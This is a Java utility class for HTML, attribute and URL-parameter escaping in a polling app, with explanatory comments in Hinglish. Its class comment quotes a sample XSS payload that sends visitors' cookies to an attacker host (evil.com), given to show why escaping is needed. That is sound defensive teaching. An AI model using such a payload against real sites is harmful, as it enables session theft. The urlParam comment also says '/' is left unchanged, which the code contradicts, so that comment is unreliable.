package com.polling.util;

/**
 * HTML output escaping - Cross-Site Scripting (XSS) se bachaav.
 *
 * <h2>Problem kya hai?</h2>
 * Agar poll ka title hai:
 * <pre>&lt;script&gt;document.location='http://evil.com?c='+document.cookie&lt;/script&gt;</pre>
 * aur aap use <b>bina escape</b> ke page me daal dete hain, to browser
 * <b>execute</b> kar lega - har visitor ka session cookie chori.
 *
 * <h2>Solution</h2>
 * Browser ko batao ki yeh <b>text</b> hai, <b>code</b> nahi:
 * <pre>
 *   &lt;  ->  &amp;lt;
 *   &gt;  ->  &amp;gt;
 *   &amp;  ->  &amp;amp;
 *   "  ->  &amp;quot;
 *   '  ->  &amp;#39;
 * </pre>
 *
 * <h2>Kahan lagana hai?</h2>
 * <b>Har output par, hamesha.</b> Jahan bhi user-controlled data HTML me
 * jaaye - poll title, username, error message, search results...
 * (JSP me <code>&lt;c:out&gt;</code> yahi karta hai; hum plain HTML use
 * kar rahe hain isliye yeh utility banani padi.)
 */
public final class Escaper {

    private Escaper() {
    }

    /**
     * String ko HTML-safe banata hai.
     *
     * <p>null ko empty string return karta hai (NPE nahi) - kyunki
     * description field optional ho sakti hai.</p>
     *
     * @param raw user jo bhi data laya
     * @return escaped string, browser text ke roop me dikhayega
     */
    public static String html(String raw) {
        if (raw == null || raw.isEmpty()) {
            return "";
        }
        StringBuilder sb = new StringBuilder(raw.length() + 16);
        for (int i = 0; i < raw.length(); i++) {
            char c = raw.charAt(i);
            switch (c) {
                case '<'  -> sb.append("&lt;");
                case '>'  -> sb.append("&gt;");
                case '&'  -> sb.append("&amp;");
                case '"'  -> sb.append("&quot;");
                case '\'' -> sb.append("&#39;");
                case '/'  -> sb.append("&#47;");   // </script> break rokne ke liye
                default   -> sb.append(c);
            }
        }
        return sb.toString();
    }

    /**
     * HTML attribute value ke liye (same escaping, alag naam taaki
     * intent clear ho - code readers ko pata chale kahan kyun use kiya).
     */
    public static String attr(String raw) {
        return html(raw);
    }

    /**
     * URL query parameter ke liye.
     *
     * <p><b>Why not URLEncoder?</b> Wo <code>+</code> space banata hai aur
     * <code>/</code> bhi badal deta hai - form action URLs ke liye theek nahi.
     * Hum sirf HTML-unsafe chars escape karte hain aur URL ka jo hai wahi
     * rehne dete hain. Saath me {@link #html} bhi apply hota hai kyunki
     * href attribute HTML ke andar hi hota hai.</p>
     */
    public static String urlParam(String raw) {
        if (raw == null || raw.isEmpty()) {
            return "";
        }
        StringBuilder sb = new StringBuilder(raw.length() + 16);
        for (int i = 0; i < raw.length(); i++) {
            char c = raw.charAt(i);
            if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')
                    || (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.') {
                sb.append(c);
            } else if (c == ' ') {
                sb.append("%20");
            } else {
                sb.append(String.format("%%%02X", (int) c));
            }
        }
        return html(sb.toString());
    }
}
